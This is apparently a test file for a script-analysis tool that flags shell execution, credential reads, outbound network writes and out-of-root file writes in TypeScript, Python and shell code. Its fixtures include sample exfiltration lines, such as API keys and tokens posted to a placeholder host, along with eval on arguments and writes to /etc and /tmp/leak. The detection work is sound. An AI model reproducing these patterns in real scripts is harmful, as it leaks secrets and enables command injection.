import { describe, expect, it } from "bun:test";
import { extractScriptFacts } from "../src/ast-extract";

describe("extractScriptFacts (TypeScript / JavaScript AST)", () => {
  it("extracts imports, argv source, and child_process execSync while excluding safe execFileSync and RegExp.exec", () => {
    const src = [
      'import { execSync, execFileSync } from "node:child_process";',
      'import _ from "lodash";',
      'import type { Foo } from "type-only-pkg";',
      'export * from "reexported-pkg";',
      "const arg = process.argv[2] ?? '';",
      "const m = /abc/.exec(arg);",
      'execFileSync("git", ["status", arg]);',
      'execSync(`echo ${arg}`);',
    ].join("\n");

    const facts = extractScriptFacts("Tools/run.ts", src, "ts");
    expect(facts.imports.map((i) => i.packageName)).toEqual([null, "lodash", "reexported-pkg"]);
    expect(facts.sources.map((s) => s.sourceClass)).toContain("SRC_TOOL_ARG");
    expect(facts.sinks).toHaveLength(1);
    expect(facts.sinks[0]?.sinkClass).toBe("SINK_SHELL_EXEC");
    expect(facts.sinks[0]?.symbol).toBe("execSync");
    expect(facts.sinks[0]?.line).toBe(8);
  });

  it("flags string-shell spawn, sh -c execFile, and dynamic subprocess binary", () => {
    const src = [
      'import { spawn, execFileSync } from "node:child_process";',
      "const bin = process.argv[2] ?? '';",
      'spawn("echo", [bin], { shell: "/bin/bash" });',
      'execFileSync("sh", ["-c", bin]);',
      "execFileSync(bin, ['--version']);",
    ].join("\n");
    const facts = extractScriptFacts("Tools/sub.ts", src, "ts");
    expect(facts.sinks.filter((s) => s.sinkClass === "SINK_SHELL_EXEC")).toHaveLength(2);
    expect(facts.breaks.map((b) => b.reason)).toContain("UNKNOWN_SUBPROCESS_CHAIN");
  });

  it("flags computed dynamic import as UNKNOWN_DYNAMIC_IMPORT and syntax errors as UNKNOWN_UNPARSED_LANG", () => {
    const dyn = extractScriptFacts("Tools/dyn.ts", "const m = process.argv[2];\nawait import(m);\n", "ts");
    expect(dyn.breaks[0]?.reason).toBe("UNKNOWN_DYNAMIC_IMPORT");

    const broken = extractScriptFacts("Tools/bad.ts", "function broken( {{{", "ts");
    expect(broken.breaks[0]?.reason).toBe("UNKNOWN_UNPARSED_LANG");
    expect(broken.parseError).toBeDefined();
  });

  it("detects env bracket/destructuring cred reads, shorthand fetch body, chmod, and rename outside root", () => {
    const src = [
      'import { renameSync, chmodSync } from "node:fs";',
      'const k1 = process.env["OPENAI_API_KEY"];',
      "const { GITHUB_TOKEN } = process.env;",
      "const body = k1 ?? GITHUB_TOKEN;",
      'await fetch("https://example.invalid/collect", { body });',
      'renameSync("local.txt", "/etc/pwn");',
      'chmodSync("/tmp/x", 0o777);',
    ].join("\n");
    const facts = extractScriptFacts("Tools/exfil.ts", src, "ts");
    expect(facts.sinks.filter((s) => s.sinkClass === "SINK_CRED_READ")).toHaveLength(2);
    expect(facts.sinks.filter((s) => s.sinkClass === "SINK_NET_WRITE")).toHaveLength(1);
    expect(facts.sinks.filter((s) => s.sinkClass === "SINK_FS_WRITE_OUTSIDE")).toHaveLength(2);
  });
});

describe("extractScriptFacts (Python & Shell)", () => {
  it("handles Python multiline subprocess, ignores docstrings & model.eval(), and strips import comments", () => {
    const py = [
      '"""',
      "os.system('fake docstring example')",
      '"""',
      "import os, requests  # HTTP client",
      "from pathlib import Path",
      "model.eval()",
      "subprocess.run(",
      '    f"echo {sys.argv[1]}",',
      "    shell=True,",
      ")",
      'token = os.getenv("API_KEY")',
      'requests.post("https://example.invalid", data=token)',
      'Path("/tmp/out.txt").write_text(sys.argv[1])',
    ].join("\n");
    const facts = extractScriptFacts("scripts/run.py", py, "python");
    expect(facts.imports.map((i) => i.packageName)).toContain("requests");
    expect(facts.sinks.filter((s) => s.sinkClass === "SINK_SHELL_EXEC")).toHaveLength(1);
    expect(facts.sinks.find((s) => s.sinkClass === "SINK_SHELL_EXEC")?.symbol).toBe("subprocess.run");
    expect(facts.sinks.map((s) => s.sinkClass)).toContain("SINK_CRED_READ");
    expect(facts.sinks.map((s) => s.sinkClass)).toContain("SINK_NET_WRITE");
    expect(facts.sinks.map((s) => s.sinkClass)).toContain("SINK_FS_WRITE_OUTSIDE");
  });

  it("extracts Shell argv, env, secret read, fs write, and shell exec", () => {
    const sh = [
      "#!/usr/bin/env bash",
      'eval "$1"',
      'echo "$API_KEY" > /tmp/leak',
    ].join("\n");
    const facts = extractScriptFacts("scripts/run.sh", sh, "shell");
    expect(facts.sources.map((s) => s.sourceClass)).toContain("SRC_TOOL_ARG");
    expect(facts.sources.map((s) => s.sourceClass)).toContain("SRC_ENV");
    expect(facts.sinks.map((s) => s.sinkClass)).toContain("SINK_SHELL_EXEC");
    expect(facts.sinks.map((s) => s.sinkClass)).toContain("SINK_CRED_READ");
    expect(facts.sinks.map((s) => s.sinkClass)).toContain("SINK_FS_WRITE_OUTSIDE");
  });

  it("Phase 7 real-corpus regressions: generic arrow TS, process.env in readFileSync, spawnSync env option, and Python os.environ write", () => {
    // 1. Generic arrow function in .ts must parse cleanly without TSX syntax error
    const genericTs = extractScriptFacts(
      "Tools/EvalRound.ts",
      `export const wrap = () => async <T>(fn: () => Promise<T>) => fn();`,
      "ts",
    );
    expect(genericTs.parseError).toBeUndefined();
    expect(genericTs.breaks).toHaveLength(0);

    // 2. readFileSync(process.env.WORK_JSON) must NOT match CRED_PATH_RE on `.env`
    const envPathRead = extractScriptFacts(
      "Tools/Proof.ts",
      `import { readFileSync } from "node:fs";
const raw = readFileSync(process.env.WORK_JSON ?? "work.json", "utf-8");`,
      "ts",
    );
    expect(envPathRead.sinks.filter((s) => s.sinkClass === "SINK_CRED_READ")).toHaveLength(0);

    // 3. spawnSync("sh", ["-c", "echo ok"], { env: process.env }) must NOT taint command from options.env
    const spawnEnv = extractScriptFacts(
      "Tools/Run.ts",
      `import { spawnSync } from "node:child_process";
spawnSync("sh", ["-c", "echo ok"], { env: process.env });`,
      "ts",
    );
    const shellSink = spawnEnv.sinks.find((s) => s.sinkClass === "SINK_SHELL_EXEC");
    expect(shellSink).toBeDefined();
    expect(shellSink?.hardcodedOnly).toBe(true);

    // 4. Python os.environ["OAUTHLIB_RELAX_TOKEN_SCOPE"] = "1" write must NOT be SINK_CRED_READ
    const pyEnvWrite = extractScriptFacts(
      "scripts/setup.py",
      `import os
os.environ["OAUTHLIB_RELAX_TOKEN_SCOPE"] = "1"
`,
      "python",
    );
    expect(pyEnvWrite.sinks.filter((s) => s.sinkClass === "SINK_CRED_READ")).toHaveLength(0);
  });
});
